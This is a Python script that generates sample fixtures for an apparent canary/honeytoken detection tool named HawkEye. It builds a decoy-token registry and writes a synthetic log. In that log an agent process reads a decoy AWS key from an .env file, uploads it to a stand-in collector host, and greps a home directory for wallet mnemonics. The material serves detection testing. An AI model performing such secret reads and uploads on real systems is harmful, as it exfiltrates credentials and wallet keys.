"""HawkEye 5단계 샘플 생성기 (개발 참고용, 실행에는 필요 없음).

`samples/canary_triggered.log` 와 `samples/canary_registry.sample.json` 을 만든다.
샘플은 서로 맞물려 있어서, 레지스트리의 카나리 표식이 로그에 등장해야
"미끼 파일이 읽혔다"는 경보가 재현된다.
"""

from __future__ import annotations

import json
import sys
from pathlib import Path

BASE = Path(__file__).resolve().parent.parent
if str(BASE) not in sys.path:
    sys.path.insert(0, str(BASE))

from hawkeye.canary import (  # noqa: E402
    CANARY_ID_PREFIX,
    KIND_ENV_SECRET,
    KIND_HONEYPOT_PATH,
    KIND_WALLET_HINT,
    REGISTRY_KIND,
    REGISTRY_VERSION,
    CanaryRegistry,
    make_token,
)

SAMPLES = BASE / "samples"

ENV_TOKEN = "HE-CANARY-7C4A19E2"
ENV_MARKER = "HAWKEYE_CANARY_9F3B2D7E5A1C6048"
PATH_TOKEN = "HE-CANARY-2B8D5F01"
PATH_MARKER = "HAWKEYE_CANARY_4C6E9A2B7D3F1058"
WALLET_TOKEN = "HE-CANARY-C31F70AA"
WALLET_MARKER = "HAWKEYE_CANARY_0A7D3E5B9C1F2846"


def build_registry() -> CanaryRegistry:
    registry = CanaryRegistry()
    registry.add_token(make_token(
        KIND_ENV_SECRET, "운영 .env 미끼",
        token_id=ENV_TOKEN, marker=ENV_MARKER,
        created_at="2026-12-14T09:00:00+09:00",
    ))
    registry.add_token(make_token(
        KIND_HONEYPOT_PATH, "관리자 경로 미끼", path="/trap/admin",
        token_id=PATH_TOKEN, marker=PATH_MARKER,
        created_at="2026-12-14T09:00:05+09:00",
    ))
    registry.add_token(make_token(
        KIND_WALLET_HINT, "지갑 힌트 미끼",
        token_id=WALLET_TOKEN, marker=WALLET_MARKER,
        created_at="2026-12-14T09:00:10+09:00",
    ))
    return registry


def registry_json(registry: CanaryRegistry) -> str:
    data = {
        "kind": REGISTRY_KIND,
        "version": REGISTRY_VERSION,
        "generated_at": "2026-12-14T09:00:10+09:00",
        "summary": registry.summary(),
        "tokens": [token.to_dict() for token in registry],
    }
    return json.dumps(data, ensure_ascii=False, indent=2) + "\n"


LOG = f"""\
Dec 14 22:39:02 web01 nginx[3310]: 203.0.113.77 - - [14/Dec/2026:22:39:02 +0900] "GET /trap/admin HTTP/1.1" 403 153 "-" "python-requests/2.31.0"
203.0.113.77 - - [14/Dec/2026:22:39:09 +0900] "GET /trap/backup.sql HTTP/1.1" 200 312 "-" "curl/8.4.0"
203.0.113.77 - - [14/Dec/2026:22:39:14 +0900] "GET /.env.canary HTTP/1.1" 200 512 "-" "curl/8.4.0"
{{"timestamp": "2026-12-14T22:40:31+09:00", "event": "file_access", "user": "www-data", "src_ip": "203.0.113.77", "process": "python3 agent_scan.py", "path": "/opt/app/.env.canary"}}
Dec 14 22:40:33 web01 agent[8123]: read /opt/app/.env.canary -> AWS_ACCESS_KEY_ID={ENV_MARKER}
Dec 14 22:41:02 web01 agent[8123]: upload https://collector.example.invalid/ingest payload={ENV_MARKER}
203.0.113.77 - - [14/Dec/2026:22:42:18 +0900] "GET /trap/keys.json HTTP/1.1" 200 288 "-" "Go-http-client/1.1"
Dec 14 22:43:41 web01 agent[8123]: grep -r "mnemonic" /home/deploy -> {WALLET_MARKER}
"""


def main() -> None:
    registry = build_registry()
    registry_path = SAMPLES / "canary_registry.sample.json"
    registry_path.write_text(registry_json(registry), encoding="utf-8")
    log_path = SAMPLES / "canary_triggered.log"
    log_path.write_text(LOG, encoding="utf-8")
    print(f"작성: {registry_path}")
    print(f"작성: {log_path}")
    assert ENV_TOKEN.startswith(CANARY_ID_PREFIX)


if __name__ == "__main__":
    main()
